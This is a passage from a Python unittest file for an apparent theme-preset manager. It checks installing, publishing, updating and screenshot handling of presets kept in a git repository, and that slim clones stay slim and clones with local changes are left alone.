        after = self.remote_files()
        self.assertEqual(before - after, {"presets/cyberpunk/wallpaper.png"})
        self.assertEqual(after - before, {"presets/cyberpunk/wallpaper.jpg", "README.md"})
        self.assertEqual(self.capture("show", "main:presets/cyberpunk/wallpaper.jpg", cwd=self.bare),
                         self.pictures["new"])
        self.capture("fsck", "--full", cwd=self.bare)
        self.assert_slim()
        self.assertEqual(self.good("push-update", "Cyberpunk")["version"], "1.0.2")

    def test_publishing_another_preset_keeps_the_ones_already_there(self):
        self.good("install", "alice/ii-presets:minimal")
        with open(os.path.join(self.presets_dir, "Mine.json"), "w", encoding="utf-8") as handle:
            json.dump(self.basic_config(), handle)
        with open(os.path.join(self.presets_dir, "Mine.png"), "wb") as handle:
            handle.write(self.pictures["new"])
        before = self.remote_files()
        self.good("publish", "Mine")
        after = self.remote_files()
        self.assertEqual(before - after, set())
        self.assertIn("presets/mine/wallpaper.png", after)
        self.assert_slim()

    def test_screenshots_are_listed_and_replaced(self):
        self.good("install", "alice/ii-presets:cyberpunk")
        self.own()
        shots = self.good("screenshots", "Cyberpunk")["screenshots"]
        with open(shots[0], "rb") as handle:
            self.assertEqual(handle.read(), self.pictures["shot"])
        extra = os.path.join(self.root, "extra.png")
        with open(extra, "wb") as handle:
            handle.write(self.pictures["new"])
        self.good("set-screenshots", "Cyberpunk", "--screenshot", extra, "--screenshot", shots[0])
        self.assert_slim()
        shots = self.good("screenshots", "Cyberpunk")["screenshots"]
        with open(shots[0], "rb") as handle:
            self.assertEqual(handle.read(), self.pictures["new"])
        self.assertFalse(self.good("set-screenshots", "Cyberpunk", "--screenshot", shots[0],
                                   "--screenshot", shots[1])["changed"])
        self.assert_slim()

    def test_an_older_full_clone_is_slimmed_at_its_own_commit(self):
        self.good("install", "alice/ii-presets:cyberpunk")
        self.make_full_clone()
        commit = self.capture("rev-parse", "HEAD")
        self.push_monorepo_remote(self.work, self.bare, "cyberpunk",
                                  manifest=self.basic_manifest(name="Cyberpunk", version="1.1.0"))
        self.assertEqual(len(self.good("check-updates")["updates"]), 1)
        self.assertEqual(self.capture("rev-parse", "HEAD"), commit)
        self.assert_slim()

    def test_a_clone_with_something_of_its_own_is_left_alone(self):
        self.good("install", "alice/ii-presets:cyberpunk")
        wallpaper = os.path.join(self.clone, "presets/cyberpunk/wallpaper.png")
        for change in ("untracked", "commit", "remote gone"):
            with self.subTest(change):
                self.make_full_clone()
                if change == "remote gone":
                    os.rename(self.bare, self.bare + ".gone")
                else:
                    with open(os.path.join(self.clone, "mine.txt"), "w", encoding="utf-8") as handle:
                        handle.write("mine")
                    if change == "commit":
                        git(["add", "-A"], self.clone)
                        git(["commit", "-m", "mine"], self.clone)
                self.store("check-updates")
                self.assertTrue(os.path.exists(wallpaper))


if __name__ == "__main__":
    unittest.main(verbosity=2)
